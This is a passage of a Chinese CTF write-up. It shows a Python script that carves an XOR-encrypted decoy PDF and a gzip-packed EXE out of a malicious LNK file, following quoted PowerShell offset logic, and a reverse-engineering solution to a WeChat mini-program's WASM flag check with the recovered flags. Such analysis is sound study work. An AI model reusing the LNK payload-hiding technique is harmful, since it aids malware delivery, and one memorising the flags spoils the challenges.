30        print(f"[+] 文件读取成功，总大小: {file_length} 字节。")
31    except FileNotFoundError:
32        print(f"[!] 错误: 文件 '{LNK_FILE}' 未找到。请检查文件名和路径。")
33        return
34
35    # --- 1. 处理 PDF 文件 ---
36    print("\n--- 正在提取和解密 PDF 文件 ---")
37    try:
38        # 根据 PowerShell 逻辑计算切片索引
39        # $stsee=$c1s2.Length-261988-35031;
40        # $encryptedData = $fbcse1[$stsee..($fbcse1.Length -35032)];
41        pdf_start_index = file_length - PDF_OFFSET_START_FROM_END
42        pdf_end_index = file_length - PDF_OFFSET_END_FROM_END
43
44        if pdf_start_index < 0 or pdf_end_index <= pdf_start_index:
45            raise ValueError("计算出的 PDF 偏移量无效。")
46
47        encrypted_pdf_data = lnk_data[pdf_start_index:pdf_end_index]
48        print(f"[+] 定位到加密的 PDF 数据 (大小: {len(encrypted_pdf_data)} 字节)")
49
50        # 执行 XOR 解密
51        decrypted_pdf_data = bytearray()
52        for i in range(len(encrypted_pdf_data)):
53            decrypted_byte = encrypted_pdf_data[i] ^ PDF_XOR_KEY[i % len(PDF_XOR_KEY)]
54            decrypted_pdf_data.append(decrypted_byte)
55
56        # 保存解密后的 PDF
57        with open(DECRYPTED_PDF_FILE, 'wb') as f:
58            f.write(decrypted_pdf_data)
59        print(f"[+] PDF 解密成功！已保存为: {DECRYPTED_PDF_FILE}")
60
61    except Exception as e:
62        print(f"[!] 提取 PDF 文件时发生错误: {e}")
63
64    # --- 2. 处理 EXE 文件 ---
65    print("\n--- 正在提取和解压 EXE 文件 ---")
66    try:
67        # 根据 PowerShell 逻辑计算切片索引
68        # $po2sdw1 = $fbcse1[($fbcse1.Length - 35031)..($fbcse1.Length - 1)];
69        exe_start_index = file_length - EXE_OFFSET_START_FROM_END
70
71        if exe_start_index < 0:
72             raise ValueError("计算出的 EXE 偏移量无效。")
73
74        compressed_exe_data = lnk_data[exe_start_index:]
75        print(f"[+] 定位到压缩的 EXE 数据 (大小: {len(compressed_exe_data)} 字节)")
76
77        # 执行 GZip 解压缩
78        decrypted_exe_data = gzip.decompress(compressed_exe_data)
79
80        # 保存解压后的 EXE
81        with open(DECRYPTED_EXE_FILE, 'wb') as f:
82            f.write(decrypted_exe_data)
83        print(f"[+] EXE 解压成功！已保存为: {DECRYPTED_EXE_FILE}")
84
85    except Exception as e:
86        print(f"[!] 提取 EXE 文件时发生错误: {e}")
87
88if __name__ == '__main__':
89    extract_and_decrypt()
```

使用 `exiftool` 查看提取出来的 `湖南绘梦有限公司管理规定.pdf` 的 exif 信息

text

```
1exiftool 湖南绘梦有限公司管理规定.pdf
```

text

```
1Create Date                     : 2025:08:15 01:37:26+08:00
2Creator                         : Chromium
3Modify Date                     : 2025:08:15 01:37:26+08:00
```

flag

```
🚩flag{2025-08-15_01:37:26}
```

#### 6/7/8

后面三问没做出来

# Reverse

## minigame

### Challenge

> 一个简单的微信小程序

### Solution

用 [biggerstar/wedecode](https://github.com/biggerstar/wedecode) 解，给出的附件没有加密，因此直接反编译就行。

通过分析反编译小程序的文件结构，我们快速定位到几个关键文件：

- `pages/index/index.js`: 小程序页面的主要逻辑，处理用户输入和界面展示
- `utils/validator.js`: 一个封装了核心校验逻辑的模块
- `utils/validator.wasm`: WebAssembly 文件，真正的校验算法所在地

`index.js` 中的代码显示，程序会检查输入字符串的长度是否为38，然后调用 `validator.js` 中的 `_validateString` 函数进行校验。

`validator.js` 的作用是加载 `validator.wasm` 模块，并将其中的导出函数（如 `_validateString`）暴露给上层调用。

由此可知解题的关键在于逆向分析 `validator.wasm` 文件。

使用 IDA Pro 对 `validator.wasm` 进行反编译得到其汇编代码，核心校验逻辑位于函数 `c` 中。

在函数 `c` 的代码中可以找到一处比较逻辑：

wasm

```wasm
1code:00B6 L1:                                     ; CODE XREF: c+18↑j
2code:00B6                 i32.const 0x26
3code:00B8                 i32.ne
4code:00B9                 if                      ; L7
5code:00BB                  i32.const 0
6code:00BD                  return
7code:00BE                 end                     ; L7
```

这段代码将输入的长度与 `0x26` (十进制的38) 进行比较，如果不相等则直接返回 `0` (失败)，这印证了 `index.js` 中的长度判断

在 `data` 段中发现一段被加载到内存地址 `0x400` 的数据，长度为38字节，推测这是用于校验的密钥或加密数据：

text

```
1data:00FF data_0:         db 0xFF, 0xF5, 0xF8, 0xFE, 0xE2, 0xFF, 0xF8, 0xFC, 0xA9
2data:0108                 db 0xFB, 0xAB, 0xAE, 0xFA, 0xAD, 0xAC, 0xA8, 0xFA, 0xAE
3data:0111                 db 0xAB, 2 dup(0xA1), 0xAF, 0xAE, 0xF8, 0xAC, 0xAF, 0xAE
4data:011A                 db 0xFC, 0xA1, 0xFA, 0xA8, 2 dup(0xFB), 0xAD, 0xFC, 0xAC
5data:0123                 db 0xAA, 0xE4
6data:0123 ; end of 'data'
```

在函数 `c` 的主循环中找到核心的校验算法：

wasm

```wasm
1code:00C1 L8:                                     ; CODE XREF: c+B3↓j
2code:00C1                  block                  ; L9
3code:00C3                   i32.load8_u [$local1+0x400]
4code:00C9                   i32.add $local1, $local2
5code:00CE                   i32.load8_s
6code:00D1                   i32.xor
7code:00D2                   local.tee $param0
8code:00D4                   i32.const 0x99
9code:00D7                   i32.eq
10code:00D8                   local.set $local0
11code:00DA                   i32.ne  $param0, 0x99
12code:00E0                   br_if   0 L9
13code:00E2                   i32.add $local1, 1
14code:00E7                   local.tee $local1
15code:00E9                   i32.const 0x26
16code:00EB                   i32.ne
17code:00EC                   br_if   1 L8
18code:00EE                  end                    ; L9
```

该算法的逻辑可以概括为：

1. 遍历输入字符串的每一个字节 `input[i]`
2. 从内存地址 `0x400` 开始，取出对应的字节 `data[i]`
3. 计算 `input[i] ^ data[i]`
4. 检查结果是否等于 `0x99`
5. 只有当所有38个字节的校验结果都为 `true` 时，整个字符串才算校验成功

根据逆向出的算法可以推导出正确的输入字节：

text

```
1input[i] = data[i] ^ 0x99
```

编写脚本解密：

python

```python
1data = [
2    0xFF, 0xF5, 0xF8, 0xFE, 0xE2, 0xFF, 0xF8, 0xFC, 0xA9, 0xFB, 0xAB, 0xAE, 0xFA, 0xAD,
3    0xAC, 0xA8, 0xFA, 0xAE, 0xAB, 0xA1, 0xA1, 0xAF, 0xAE, 0xF8, 0xAC, 0xAF, 0xAE, 0xFC,
4    0xA1, 0xFA, 0xA8, 0xFB, 0xFB, 0xAD, 0xFC, 0xAC, 0xAA, 0xE4
5]
6
7key = 0x99
8flag = ""
9
10for byte in data:
11    flag += chr(byte ^ key)
12
13print(flag)
```

运行脚本得到 flag

### FLAG

flag

```
🚩flag{fae0b27c451c728867a567e8c1bb4e53}
```
